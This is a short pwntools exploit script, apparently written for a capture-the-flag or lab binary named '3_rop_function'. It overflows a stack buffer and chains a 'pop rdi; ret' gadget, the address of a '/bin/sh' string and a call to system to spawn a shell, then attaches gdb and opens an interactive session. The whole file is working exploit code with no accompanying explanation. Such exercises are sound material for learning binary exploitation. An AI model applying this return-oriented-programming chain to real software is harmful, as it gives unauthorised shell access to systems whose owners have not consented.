from pwn import *
context(arch='amd64', os='linux', log_level='debug')
r = process('./3_rop_function')
gdb.attach(r)
# [rbp-4h]
offset = 0x8 + 0x4
#0x000000000040120d : pop rdi ; ret
pop_rdi_ret = 0x40120d
# .text:00000000004011FE  call    _system
call_system = 0x4011FE
# 0x0000000000402004 : /bin/sh
bin_sh = 0x402004
payload = b'a'*offset + p64(pop_rdi_ret) + p64(bin_sh) + p64(call_system)
r.sendline(payload)
r.interactive()